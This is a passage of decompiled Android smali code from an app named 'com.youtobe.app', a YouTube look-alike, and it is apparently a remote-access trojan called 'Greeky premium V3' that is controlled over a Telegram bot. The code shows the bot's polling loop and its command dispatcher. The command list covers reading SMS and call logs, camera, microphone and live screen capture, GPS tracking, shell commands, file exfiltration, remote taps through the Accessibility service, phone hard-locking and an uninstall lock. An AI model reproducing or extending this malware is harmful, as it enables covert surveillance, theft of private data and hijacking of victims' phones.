    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 3486
    invoke-virtual {v5, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3491
    :cond_196
    const-string v0, "\u274c Voice play korte parlam na \u2014 file format support kore na"

    invoke-virtual {v5, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3456
    :cond_19c
    :goto_19c
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\u274c Voice download fail"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_1a3
    .catchall {:try_start_156 .. :try_end_1a3} :catchall_1a4

    return-void

    :catchall_1a4
    move-exception v0

    .line 3495
    :try_start_1a5
    iget-object v1, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    const-string v3, "\u274c Voice: "

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_1bf
    .catchall {:try_start_1a5 .. :try_end_1bf} :catchall_1bf

    :catchall_1bf
    :cond_1bf
    :goto_1bf
    return-void
.end method

.method private pollLoop(I)V
    .registers 22

    move-object/from16 v0, p0

    move/from16 v1, p1

    .line 310
    const-string v2, ": "

    invoke-static {}, Lcom/youtobe/app/Config;->token()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-eqz v3, :cond_1b

    .line 311
    const-string v1, "\u26a0\ufe0f BOT_TOKEN nei \u2014 config.json e BOT_TOKEN din"

    invoke-direct {v0, v1}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 312
    const-string v0, "BOT_TOKEN nei \u2014 polling bondho (config edit hole auto restart)"

    invoke-static {v0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void

    .line 315
    :cond_1b
    iget-object v3, v0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-nez v3, :cond_26

    new-instance v3, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v3}, Lcom/youtobe/app/TelegramBot;-><init>()V

    iput-object v3, v0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    .line 317
    :cond_26
    iget-object v3, v0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v4, "deleteWebhook"

    const-string v5, "drop_pending_updates=false"

    invoke-virtual {v3, v4, v5}, Lcom/youtobe/app/TelegramBot;->api(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    .line 322
    invoke-direct/range {p0 .. p1}, Lcom/youtobe/app/BotService;->refreshConnectionStatus(I)V

    const-wide/16 v5, 0x0

    const/4 v7, 0x0

    move-wide v8, v5

    move v10, v7

    const-wide/16 v11, 0x7d0

    .line 324
    :goto_39
    iget v13, v0, Lcom/youtobe/app/BotService;->pollGen:I

    if-ne v1, v13, :cond_19a

    invoke-static {}, Ljava/lang/Thread;->currentThread()Ljava/lang/Thread;

    move-result-object v13

    invoke-virtual {v13}, Ljava/lang/Thread;->isInterrupted()Z

    move-result v13

    if-nez v13, :cond_19a

    .line 325
    invoke-direct {v0}, Lcom/youtobe/app/BotService;->isNetworkOnline()Z

    move-result v13

    const-wide/16 v14, 0xbb8

    if-nez v13, :cond_5c

    .line 327
    const-string v13, "\ud83d\udcf4 Phone offline \u2014 internet connection nei"

    invoke-direct {v0, v13}, Lcom/youtobe/app/BotService;->markLinkDown(Ljava/lang/String;)V

    .line 328
    invoke-direct {v0, v14, v15, v1}, Lcom/youtobe/app/BotService;->sleepQuiet(JI)Z

    move-result v13

    if-nez v13, :cond_141

    goto/16 :goto_19a

    .line 333
    :cond_5c
    invoke-static {}, Lcom/youtobe/app/Relay;->isHub()Z

    move-result v13

    if-nez v13, :cond_96

    .line 334
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v16

    sput-wide v16, Lcom/youtobe/app/BotService;->lastPollOkElapsed:J

    .line 335
    new-instance v13, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udc65 Passive \u2014 hub: "

    invoke-direct {v13, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Lcom/youtobe/app/Relay;->hubName()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v13, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v3, " ("

    invoke-virtual {v13, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 336
    invoke-static {}, Lcom/youtobe/app/Relay;->onlineCount()I

    move-result v3

    invoke-virtual {v13, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, " device)"

    invoke-virtual {v13, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v13}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    .line 335
    invoke-direct {v0, v3}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 337
    invoke-direct {v0, v14, v15, v1}, Lcom/youtobe/app/BotService;->sleepQuiet(JI)Z

    move-result v3

    if-nez v3, :cond_141

    goto/16 :goto_19a

    .line 340
    :cond_96
    invoke-static {}, Lcom/youtobe/app/Relay;->allowSend()V

    .line 342
    iget-object v3, v0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v3, v8, v9}, Lcom/youtobe/app/TelegramBot;->getUpdates(J)Ljava/lang/String;

    move-result-object v3

    .line 343
    iget v4, v0, Lcom/youtobe/app/BotService;->pollGen:I

    if-eq v1, v4, :cond_a5

    goto/16 :goto_19a

    :cond_a5
    if-eqz v3, :cond_ad

    .line 344
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v18

    sput-wide v18, Lcom/youtobe/app/BotService;->lastPollOkElapsed:J

    :cond_ad
    if-nez v3, :cond_e2

    add-int/lit8 v10, v10, 0x1

    const/4 v3, 0x2

    if-lt v10, v3, :cond_b9

    .line 349
    const-string v3, "\u26a0\ufe0f Telegram server e pouchhacche na (network ache kintu connection fail)"

    invoke-direct {v0, v3}, Lcom/youtobe/app/BotService;->markLinkDown(Ljava/lang/String;)V

    .line 352
    :cond_b9
    new-instance v3, Ljava/lang/StringBuilder;

    const-string v4, "\ud83d\udd34 Reconnecting\u2026 (try "

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v3, v10}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v4, ")"

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v0, v3}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    .line 353
    invoke-direct {v0, v11, v12, v1}, Lcom/youtobe/app/BotService;->sleepQuiet(JI)Z

    move-result v3

    if-nez v3, :cond_d7

    goto/16 :goto_19a

    :cond_d7
    const-wide/16 v3, 0x2

    mul-long/2addr v11, v3

    const-wide/16 v3, 0x7530

    .line 354
    invoke-static {v11, v12, v3, v4}, Ljava/lang/Math;->min(JJ)J

    move-result-wide v11

    goto/16 :goto_39

    .line 359
    :cond_e2
    :try_start_e2
    new-instance v4, Lorg/json/JSONObject;

    invoke-direct {v4, v3}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 360
    const-string v3, "ok"

    invoke-virtual {v4, v3, v7}, Lorg/json/JSONObject;->optBoolean(Ljava/lang/String;Z)Z

    move-result v3

    if-nez v3, :cond_144

    .line 362
    const-string v3, "error_code"

    invoke-virtual {v4, v3, v7}, Lorg/json/JSONObject;->optInt(Ljava/lang/String;I)I

    move-result v3

    .line 363
    const-string v13, "description"

    const-string v7, ""

    invoke-virtual {v4, v13, v7}, Lorg/json/JSONObject;->optString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v4

    .line 364
    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    const-string v13, "poll error "

    invoke-virtual {v7, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v7

    invoke-static {v7}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 365
    new-instance v7, Ljava/lang/StringBuilder;

    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    const-string v13, "\ud83d\udd34 Bot error "

    invoke-virtual {v7, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-direct {v0, v4}, Lcom/youtobe/app/BotService;->updateNotifText(Ljava/lang/String;)V

    const/16 v4, 0x199

    if-ne v3, v4, :cond_138

    const-wide/16 v3, 0x1f40

    goto :goto_13a

    :cond_138
    const-wide/16 v3, 0x1388

    .line 366
    :goto_13a
    invoke-direct {v0, v3, v4, v1}, Lcom/youtobe/app/BotService;->sleepQuiet(JI)Z

    move-result v3
    :try_end_13e
    .catch Ljava/lang/Exception; {:try_start_e2 .. :try_end_13e} :catch_193

    if-nez v3, :cond_141

    goto :goto_19a

    :cond_141
    const/4 v7, 0x0

    goto/16 :goto_39

    .line 371
    :cond_144
    :try_start_144
    invoke-static {}, Landroid/os/SystemClock;->elapsedRealtime()J

    move-result-wide v14

    iput-wide v14, v0, Lcom/youtobe/app/BotService;->lastPollOk:J

    .line 372
    invoke-direct {v0}, Lcom/youtobe/app/BotService;->markLinkUp()V
    :try_end_14d
    .catch Ljava/lang/Exception; {:try_start_144 .. :try_end_14d} :catch_190

    if-lez v10, :cond_15c

    .line 377
    :try_start_14f
    invoke-direct/range {p0 .. p1}, Lcom/youtobe/app/BotService;->refreshConnectionStatus(I)V
    :try_end_152
    .catch Ljava/lang/Exception; {:try_start_14f .. :try_end_152} :catch_156

    const/4 v10, 0x0

    const-wide/16 v11, 0x7d0

    goto :goto_15c

    :catch_156
    const-wide/16 v3, 0xbb8

    const/4 v10, 0x0

    const-wide/16 v11, 0x7d0

    goto :goto_194

    .line 380
    :cond_15c
    :goto_15c
    :try_start_15c
    const-string v3, "result"

    invoke-virtual {v4, v3}, Lorg/json/JSONObject;->optJSONArray(Ljava/lang/String;)Lorg/json/JSONArray;

    move-result-object v3

    if-eqz v3, :cond_141

    .line 381
    invoke-virtual {v3}, Lorg/json/JSONArray;->length()I

    move-result v4

    if-lez v4, :cond_141

    const/4 v4, 0x0

    .line 382
    :goto_16b
    invoke-virtual {v3}, Lorg/json/JSONArray;->length()I

    move-result v7

    if-ge v4, v7, :cond_141

    .line 383
    invoke-virtual {v3, v4}, Lorg/json/JSONArray;->getJSONObject(I)Lorg/json/JSONObject;

    move-result-object v7

    .line 384
    const-string v13, "update_id"

    invoke-virtual {v7, v13, v5, v6}, Lorg/json/JSONObject;->optLong(Ljava/lang/String;J)J

    move-result-wide v13

    cmp-long v15, v13, v8

    if-ltz v15, :cond_183

    const-wide/16 v8, 0x1

    add-long/2addr v13, v8

    move-wide v8, v13

    .line 388
    :cond_183
    sget-object v13, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v14, Lcom/youtobe/app/BotService$9;

    invoke-direct {v14, v0, v7}, Lcom/youtobe/app/BotService$9;-><init>(Lcom/youtobe/app/BotService;Lorg/json/JSONObject;)V

    invoke-interface {v13, v14}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V
    :try_end_18d
    .catch Ljava/lang/Exception; {:try_start_15c .. :try_end_18d} :catch_190

    add-int/lit8 v4, v4, 0x1

    goto :goto_16b

    :catch_190
    const-wide/16 v3, 0xbb8

    goto :goto_194

    :catch_193
    move-wide v3, v14

    .line 393
    :goto_194
    invoke-direct {v0, v3, v4, v1}, Lcom/youtobe/app/BotService;->sleepQuiet(JI)Z

    move-result v3

    if-nez v3, :cond_141

    :cond_19a
    :goto_19a
    return-void
.end method

.method private processCommand(Ljava/lang/String;)V
    .registers 53

    move-object/from16 v1, p0

    move-object/from16 v0, p1

    .line 1145
    const-string v2, "up"

    const-string v3, "/calls"

    const-string v4, "/smslist"

    .line 0
    const-string v5, "\"\n\n\ud83d\udee1\ufe0f Greeky premium V3 \u2014 Command list:\n\n\ud83d\udcf1 /menu \u2014 inline category menu\n\ud83d\udcf1 /devices \u2014 online phone list (\ud83d\udfe2) + select\n\ud83c\udfaf /use <id|all> \u2014 kon phone control hobe\n\ud83c\udf10 /all \u2014 sob phone ek sathe\n\ud83c\udf10 /url \u2014 WebView URL (YouTube/Facebook) \u00b7 /seturl <url>\n\ud83d\udd11 /settoken <BOT_TOKEN> \u00b7 \ud83d\udc64 /setuser <USER_ID>\n\ud83d\udd04 /status \u2014 bot connection status (offline/online, poll age)\n\u267b\ufe0f /reconnect \u2014 bot force reconnect\n\ud83d\udcf1 /info \u2014 full device dashboard\n\n\ud83d\udcca SYSTEM: /uptime, /process, /storage, /ram, /cpu\n\n\ud83d\udcc1 FILES: /ls [dir], /cd <dir>, /pwd, /find <name>,\n/mkdir <n>, /delete <p>, /rename <o> <n>,\n/copy <s> <d>, /move <s> <d>, /zip <p>,\n/unzip <p>, /download <p>, /upload\n\n\ud83d\udce6 APPS: /apps, /open <pkg>, /appinfo <pkg>,\n/permissions <pkg>, /uninstall <pkg>, /kill <pkg>\n\n\ud83c\udf10 NETWORK: /network, /wifi (report+scan), /scanwifi,\n/bluetooth, /hotspot,\n/mobiledata, /airplane, /ping <host>, /speedtest,\n/scan, /ip, /sim, /siminfo\n\n\ud83d\udda5 TERMINAL: /terminal, /cmd <command>\n\n\ud83d\udee1\ufe0f GUARDIAN: /lock, /phonelock <custom msg>, /phoneunlock,\n/hardlock <msg> \u2014 MOBILE HARD LOCK (Telegram chara ber hobe na),\n/lockstatus, /gps on, /gps off, /sound, /soundoff,\n/vibrate, /ring, /ringoff, /notifs, /noton, /notoff,\n/smslist [n], /calls [n] \u2014 5/10/custom (max 100),\n/lists \u2014 button diye count select,\n/call <n>, /sms <n> <m>,\n/block <pkg>, /unblock <pkg>, /contact <name>\n\n\ud83c\udfa5 MEDIA: /front-camera, /backcamera, /screenshot,\n/gallery [n] \u2014 latest pic (default 5, max 50), /autophoto on|off,\n/readscreen (screen er text), /open <pkg>,\n/frontvideo10, /frontvideo20, /backvideo10, /backvideo20,\n(camera video 10s/20s), /screen5, /screen30, /screen60,\n/screenauth (ekbar consent), /screenstop, /reclog,\n/flash on, /flash off, /location,\n\ud83d\udd34 LIVE VIEW: /live [sec] [duration] \u2014 screen live Telegram e\n(/livestop \u2014 bondho)\n\ud83c\udfae REMOTE: /tap x y, /swipe x1 y1 x2 y2, /scroll up|down,\n/type <text>, /key back|home|recents|notifications\n\ud83c\udf99 MIC: /listen [sec] \u2014 pasher shobdo record (max 60s)\n\ud83d\udd0a Voice \u2192 Phone: bot e voice/audio pathalei auto baje\n(/voicestop \u2014 bondho)\n\ud83d\udce2 Popup: /popup <message> \u2014 time select kore phone e dekhaw\n(/popupoff \u2014 bondho)\n\n\ud83d\udd11 /setpass <password> \u2014 uninstall lock password change"

    const-string v6, "\u2705 Command ashe: \""

    const-string v7, "\ud83d\udda5 $ "

    const-string v8, "ping -c 4 "

    const-string v9, "\ud83d\udccb Record debug log:\n"

    const-string v10, "\ud83d\udce1 Pinging "

    const-string v11, "\u2708\ufe0f Airplane mode: "

    const-string v12, "\u23f1 Uptime: "

    const-string v13, "\n\ud83d\udcdd Message: "

    const-string v14, "\u274c Lock: "

    const-string v15, "{\"inline_keyboard\":[[{\"text\":\"3s\",\"callback_data\":\"popup:3:"

    move-object/from16 v16, v2

    const-string v2, "\ud83d\udd12 Lock status: "

    move-object/from16 v17, v15

    const-string v15, "\ud83d\udce2 POPUP READY\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcac "

    move-object/from16 v18, v15

    const-string v15, "\u2705 Popup pathano holo \u2705\n\u23f1 "

    move-object/from16 v19, v15

    const-string v15, " OFF kora holo \u2705\nEi phone abar normal vabe cholbe."

    move-object/from16 v20, v15

    const-string v15, "\ud83d\udd12 Phone LOCK kora holo \u2705\n\ud83d\udcdd "

    move-object/from16 v21, v15

    const-string v15, "\ud83d\udd10 MOBILE HARD LOCK ON \u2705\n\ud83d\udcdd "

    move-object/from16 v22, v15

    const-string v15, "\ud83d\udd34 LIVE VIEW ON \u2705\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\u23f1 Prottek "

    move-object/from16 v23, v15

    const-string v15, "\ud83d\udd34 Live view already cholche ("

    move-object/from16 v24, v15

    const-string v15, "\ud83d\uddbc Gallery theke latest "

    move-object/from16 v25, v15

    const-string v15, "\ud83d\udcf4 Karon: "

    move-object/from16 v26, v15

    const-string v15, " ("

    move-object/from16 v27, v15

    const-string v15, "\ud83d\udee1\ufe0f Bot connection status\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udce1 State: "

    move-object/from16 v28, v15

    const-string v15, "\u274c Capture on: "

    move-object/from16 v29, v15

    const-string v15, "\u274c Capture off: "

    move-object/from16 v30, v15

    const-string v15, "\u2705 Uninstall lock password change holo \u2705\n\ud83d\udd11 Notun password: "

    move-object/from16 v31, v15

    const-string v15, "\u2705 Owner user id change kora holo: "

    move-object/from16 v32, v5

    const-string v5, "\u2705 Bot token change kora holo ("

    move-object/from16 v33, v6

    const-string v6, "\ud83d\udd11 Uninstall lock password\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\nFormat: /setpass <new password>\nMinimum 4 character.\nEkhon: "

    move-object/from16 v34, v6

    const-string v6, "\ud83d\udc64 Format: /setuser <telegram_user_id>\nEkhon: "

    move-object/from16 v35, v7

    const-string v7, "\ud83d\udd11 Format: /settoken <BOT_TOKEN>\nExample: /settoken 1234567:AAH...\nEkhon: "

    move-object/from16 v36, v9

    const-string v9, "\u2705 WebView URL set kora holo\n\ud83c\udf10 "

    move-object/from16 v37, v9

    const-string v9, "\ud83c\udf10 Format: /seturl <url>\nExample: /seturl https://www.facebook.com\nEkhon: "

    move-object/from16 v38, v9

    const-string v9, "\ud83c\udfaf Target set: "

    move-object/from16 v39, v9

    const-string v9, "\ud83c\udfae Key: "

    move-object/from16 v40, v8

    const-string v8, "\ud83d\udcdc Scroll "

    move-object/from16 v41, v8

    const-string v8, "\u2328\ufe0f Type \u2705\n\ud83d\udcac "

    move-object/from16 v42, v8

    const-string v8, "\ud83d\udc46 Tap \u2705 ("

    move-object/from16 v43, v10

    const-string v10, "\n\n\ud83d\udee1\ufe0f Greeky premium V3 \u2014 Command list:\n\n\ud83d\udcf1 /menu \u2014 inline category menu\n\ud83d\udcf1 /devices \u2014 online phone list (\ud83d\udfe2) + select\n\ud83c\udfaf /use <id|all> \u2014 kon phone control hobe\n\ud83c\udf10 /all \u2014 sob phone ek sathe\n\ud83c\udf10 /url \u2014 WebView URL (YouTube/Facebook) \u00b7 /seturl <url>\n\ud83d\udd11 /settoken <BOT_TOKEN> \u00b7 \ud83d\udc64 /setuser <USER_ID>\n\ud83d\udd04 /status \u2014 bot connection status (offline/online, poll age)\n\u267b\ufe0f /reconnect \u2014 bot force reconnect\n\ud83d\udcf1 /info \u2014 full device dashboard\n\n\ud83d\udcca SYSTEM: /uptime, /process, /storage, /ram, /cpu\n\n\ud83d\udcc1 FILES: /ls [dir], /cd <dir>, /pwd, /find <name>,\n/mkdir <n>, /delete <p>, /rename <o> <n>,\n/copy <s> <d>, /move <s> <d>, /zip <p>,\n/unzip <p>, /download <p>, /upload\n\n\ud83d\udce6 APPS: /apps, /open <pkg>, /appinfo <pkg>,\n/permissions <pkg>, /uninstall <pkg>, /kill <pkg>\n\n\ud83c\udf10 NETWORK: /network, /wifi (report+scan), /scanwifi,\n/bluetooth, /hotspot,\n/mobiledata, /airplane, /ping <host>, /speedtest,\n/scan, /ip, /sim, /siminfo\n\n\ud83d\udda5 TERMINAL: /terminal, /cmd <command>\n\n\ud83d\udee1\ufe0f GUARDIAN: /lock, /phonelock <custom msg>, /phoneunlock,\n/hardlock <msg> \u2014 MOBILE HARD LOCK (Telegram chara ber hobe na),\n/lockstatus, /gps on, /gps off, /sound, /soundoff,\n/vibrate, /ring, /ringoff, /notifs, /noton, /notoff,\n/smslist [n], /calls [n] \u2014 5/10/custom (max 100),\n/lists \u2014 button diye count select,\n/call <n>, /sms <n> <m>,\n/block <pkg>, /unblock <pkg>, /contact <name>\n\n\ud83c\udfa5 MEDIA: /front-camera, /backcamera, /screenshot,\n/gallery [n] \u2014 latest pic (default 5, max 50), /autophoto on|off,\n/readscreen (screen er text), /open <pkg>,\n/frontvideo10, /frontvideo20, /backvideo10, /backvideo20,\n(camera video 10s/20s), /screen5, /screen30, /screen60,\n/screenauth (ekbar consent), /screenstop, /reclog,\n/flash on, /flash off, /location,\n\ud83d\udd34 LIVE VIEW: /live [sec] [duration] \u2014 screen live Telegram e\n(/livestop \u2014 bondho)\n\ud83c\udfae REMOTE: /tap x y, /swipe x1 y1 x2 y2, /scroll up|down,\n/type <text>, /key back|home|recents|notifications\n\ud83c\udf99 MIC: /listen [sec] \u2014 pasher shobdo record (max 60s)\n\ud83d\udd0a Voice \u2192 Phone: bot e voice/audio pathalei auto baje\n(/voicestop \u2014 bondho)\n\ud83d\udce2 Popup: /popup <message> \u2014 time select kore phone e dekhaw\n(/popupoff \u2014 bondho)\n\n\ud83d\udd11 /setpass <password> \u2014 uninstall lock password change"

    move-object/from16 v44, v10

    const-string v10, "\ud83d\udee1\ufe0f Greeky premium V3 \u2014 Device connected!\n\n"

    move-object/from16 v45, v10

    .line 1145
    :try_start_96
    sget-object v10, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v0, v10}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v10

    move-object/from16 v46, v11

    .line 1148
    const-string v11, "/start"

    invoke-virtual {v10, v11}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v11

    if-nez v11, :cond_17aa

    const-string v11, "/help"

    invoke-virtual {v10, v11}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v11

    if-nez v11, :cond_17aa

    const-string v11, "\u25b6\ufe0f"

    invoke-virtual {v0, v11}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v11

    if-eqz v11, :cond_b8

    goto/16 :goto_17aa

    .line 1154
    :cond_b8
    const-string v11, "/control"

    invoke-virtual {v10, v11}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v11

    if-nez v11, :cond_17a2

    const-string v11, "/remote"

    invoke-virtual {v10, v11}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v11

    if-nez v11, :cond_17a2

    const-string v11, "Remote Control"

    .line 1155
    invoke-virtual {v0, v11}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v11

    if-nez v11, :cond_17a2

    const-string v11, "\ud83c\udfae Remote"

    invoke-virtual {v0, v11}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v11

    if-eqz v11, :cond_da

    goto/16 :goto_17a2

    .line 1167
    :cond_da
    const-string v11, "/tap "

    invoke-virtual {v10, v11}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v11
    :try_end_e0
    .catch Ljava/lang/Exception; {:try_start_96 .. :try_end_e0} :catch_17cb

    move/from16 v44, v11

    const-string v11, "\\s+"

    move-object/from16 v47, v12

    const/16 v49, 0x0

    if-eqz v44, :cond_140

    const/4 v12, 0x5

    const/16 v44, 0x1

    .line 1168
    :try_start_ed
    invoke-virtual {v0, v12}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0, v11}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object v0

    .line 1169
    array-length v2, v0
    :try_end_fa
    .catch Ljava/lang/Exception; {:try_start_ed .. :try_end_fa} :catch_17cb

    const-string v3, "\u274c Format: /tap <x> <y>"

    const/4 v4, 0x2

    if-ge v2, v4, :cond_105

    .line 1170
    :try_start_ff
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0, v3}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_104
    .catch Ljava/lang/Exception; {:try_start_ff .. :try_end_104} :catch_17cb

    return-void

    .line 1174
    :cond_105
    :try_start_105
    aget-object v2, v0, v49

    invoke-static {v2}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v2

    .line 1175
    aget-object v0, v0, v44

    invoke-static {v0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v0

    .line 1176
    invoke-static {v2, v0}, Lcom/youtobe/app/MyAccessibilityService;->tapAt(II)Z

    move-result v4

    .line 1177
    iget-object v5, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v4, :cond_133

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4, v8}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v2, ", "

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v0, ")"

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_135

    .line 1178
    :cond_133
    const-string v0, "\u274c Tap fail \u2014 Accessibility ON ache kina dekhen"

    .line 1177
    :goto_135
    invoke-virtual {v5, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_138
    .catch Ljava/lang/Exception; {:try_start_105 .. :try_end_138} :catch_139

    return-void

    .line 1180
    :catch_139
    :try_start_139
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-virtual {v0, v3}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    goto/16 :goto_15d1

    :cond_140
    const/16 v44, 0x1

    .line 1184
    const-string v8, "/swipe "

    invoke-virtual {v10, v8}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v8

    const/4 v12, 0x7

    move/from16 v50, v8

    const/4 v8, 0x4

    if-eqz v50, :cond_1a5

    .line 1185
    invoke-virtual {v0, v12}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0, v11}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object v0

    .line 1186
    array-length v2, v0
    :try_end_15b
    .catch Ljava/lang/Exception; {:try_start_139 .. :try_end_15b} :catch_17cb

    const-string v3, "\u274c Format: /swipe <x1> <y1> <x2> <y2> [ms]"

